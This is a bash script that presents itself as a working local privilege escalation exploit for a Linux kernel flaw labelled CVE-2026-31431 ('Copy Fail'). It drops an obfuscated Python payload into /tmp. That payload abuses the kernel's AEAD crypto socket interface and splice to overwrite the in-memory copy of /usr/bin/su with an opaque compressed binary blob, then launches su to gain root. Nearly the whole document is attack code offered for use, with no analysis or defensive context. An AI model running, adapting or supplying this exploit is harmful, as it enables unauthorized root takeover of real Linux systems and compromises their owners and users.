#!/bin/bash
# CVE-2026-31431 — Copy Fail LPE (Linux Kernel algif_aead page-cache corruption)
# Exploits a logic flaw in authencesn to do a controlled 4-byte write into
# the page cache of /usr/bin/su, then runs su to get root.
# Works on nearly all Linux distros shipped since 2017, no race, no offsets.

echo "=========================================="
echo "  CVE-2026-31431 — Copy Fail LPE"
echo "=========================================="

# Step 1: Check if vulnerable
echo "[*] Checking if kernel module algif_aead is available..."
if modprobe -n algif_aead 2>/dev/null || grep -q algif_aead /proc/modules 2>/dev/null || [ -f /lib/modules/$(uname -r)/kernel/crypto/algif_aead.ko* ]; then
  echo "[+] algif_aead module available — likely vulnerable"
else
  echo "[-] algif_aead module not found — may not be vulnerable"
  echo "[*] Continuing anyway..."
fi

echo "[*] Kernel: $(uname -r)"
echo "[*] Distro: $(cat /etc/os-release 2>/dev/null | grep PRETTY_NAME | cut -d= -f2)"
echo ""

# Step 2: Write exploit
cat > /tmp/copyfail.py << 'PYEOF'
#!/usr/bin/env python3
import os as g,zlib,socket as s
def d(x):return bytes.fromhex(x)
def c(f,t,c):
 a=s.socket(38,5,0);a.bind(("aead","authencesn(hmac(sha256),cbc(aes))"));h=279;v=a.setsockopt;v(h,1,d('0800010000000010'+'0'*64));v(h,5,None,4);u,_=a.accept();o=t+4;i=d('00');u.sendmsg([b"A"*4+c],[(h,3,i*4),(h,2,b'\x10'+i*19),(h,4,b'\x08'+i*3),],32768);r,w=g.pipe();n=g.splice;n(f,w,o,offset_src=0);n(r,u.fileno(),o)
 try:u.recv(8+t)
 except:0
f=g.open("/usr/bin/su",0);i=0;e=zlib.decompress(d("78daab77f57163626464800126063b0610af82c101cc7760c0040e0c160c301d209a154d16999e07e5c1680601086578c0f0ff864c7e568f5e5b7e10f75b9675c44c7e56c3ff593611fcacfa499979fac5190c0c0c0032c310d3"))
while i<len(e):c(f,i,e[i:i+4]);i+=4
g.system("su")
PYEOF

chmod +x /tmp/copyfail.py

echo "[*] Exploit written to /tmp/copyfail.py"
echo "[*] Running exploit..."
echo ""

python3 /tmp/copyfail.py
